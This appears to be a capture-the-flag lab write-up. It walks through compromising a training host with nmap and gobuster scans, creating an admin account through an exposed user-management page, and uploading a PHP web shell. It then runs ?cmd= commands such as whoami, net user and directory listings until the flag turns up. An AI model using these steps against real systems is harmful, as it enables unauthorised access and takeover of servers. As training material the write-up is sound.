# WEEK-3-PwnDrive-Academy

### 1. Reconnaissance (Information Gathering)

Always start with nmap to scan for open port and services.

```nmap -sC -sV -Pn -vv 10.150.150.11```
<img width="1256" height="882" alt="Scanning 1" src="https://github.com/user-attachments/assets/96e2dbab-8178-4e16-8a51-8eeee7ba5f13" />
<img width="813" height="926" alt="Scanning 2" src="https://github.com/user-attachments/assets/12db3cbe-456d-41b6-8316-69f9347974dc" />
<img width="788" height="412" alt="Scanning 3" src="https://github.com/user-attachments/assets/38dedf71-d3b9-4626-92a8-f445a36f3359" />

## **2. Scanning & Enumeration**

### Web Enumeration

**Gobuster**

```
 gobuster dir -u http://10.150.150.11 -w /usr/share/wordlists/dirb/common.txt
```

<img width="782" height="826" alt="gosbuster 1" src="https://github.com/user-attachments/assets/ebfcf3ce-6067-49a9-9d8c-5d443d1805f3" />
<img width="939" height="419" alt="gosbuster 2" src="https://github.com/user-attachments/assets/e5bf0e10-670f-4c22-80d0-f0545b309e89" />

### Discovered:

- `/upload`
- `/admin`

`/upload`

<img width="1278" height="518" alt="Index upload" src="https://github.com/user-attachments/assets/71585124-3b08-4aae-b0e6-c0cb3a795126" />

`/admin`

<img width="1276" height="514" alt="index of admin" src="https://github.com/user-attachments/assets/ecfc8868-4fc6-4904-99c3-ffc9510fee4e" />

```latex
http://10.150.150.11/admin/addedituser.php
```

<img width="1395" height="838" alt="create user" src="https://github.com/user-attachments/assets/221a6386-e1ad-4707-b75e-21d0f43e555c" />

### Findings:

- `/upload` → directory indexing enabled
- `/admin/addedituser.php` → user management exposed

## **3. Gaining Access (Exploitation)**

### Vulnerability Identified:

- **Improper Access Control**
- Ability to:
    - Access admin panel
    - Create new users
    - Assign admin role (Full administrative access to web panel)

So i add **Kalid:Kalid** with **role:admin**

We can also view a list of user.

<img width="1251" height="649" alt="Manage User Admin" src="https://github.com/user-attachments/assets/4835cfef-d861-494a-82d4-f64cbffdda13" />

### Next Exploit: File Upload Vulnerability

- Upload functionality available
- No validation on file type

➡️ Uploaded malicious PHP file (web shell attempt)

Then i found that i can add a file. So lets try to upload the reverse shell.

<img width="1253" height="557" alt="Screenshot 2026-04-15 212824" src="https://github.com/user-attachments/assets/eabd8167-bc36-4103-9e78-14521f9ea27b" />

<img width="1274" height="600" alt="shell php" src="https://github.com/user-attachments/assets/297c940d-08ad-45a9-bdfc-fc0cf36d5b05" />

Nothing happen. 

Lets try Command Injection via web shell

```
?cmd=whoami
```

<img width="1276" height="554" alt="execution confirmed RCE" src="https://github.com/user-attachments/assets/e155c424-726d-431a-9b7e-31f231cbac44" />

Successful execution confirmed RCE

## **4. Maintaining Access (Post-Exploitation)**

```
?cmd=hostname
```

<img width="975" height="138" alt="image" src="https://github.com/user-attachments/assets/2c9b2227-5cbb-49be-9848-536185dcbbd9" />

```
?cmd=net user
```

<img width="975" height="152" alt="image" src="https://github.com/user-attachments/assets/b3a79363-7fb2-4ee8-9885-3c8fa6343805" />

## 5. Privilege Escalation & Lateral Movement

```
?cmd=dir+C:\Users
```
<img width="1278" height="398" alt="cmd=dir CUsers" src="https://github.com/user-attachments/assets/e59c4186-2fbd-4087-8bce-ce77b4b0bcb0" />

```
?cmd=dir+C:\Users\Administrator\
```
<img width="1270" height="484" alt="cmd=dir CUsersAdministrator" src="https://github.com/user-attachments/assets/c84d5fe1-a238-4907-8159-f59f65fe031b" />

```
?cmd=dir+C:\Users\Administrator\Desktop
```
<img width="1275" height="422" alt="cmd=dir CUsersAdministratorDesktop" src="https://github.com/user-attachments/assets/747abe6b-83d6-4f18-a972-45857dfd78f6" />

THERE IT IS FLAG1!!






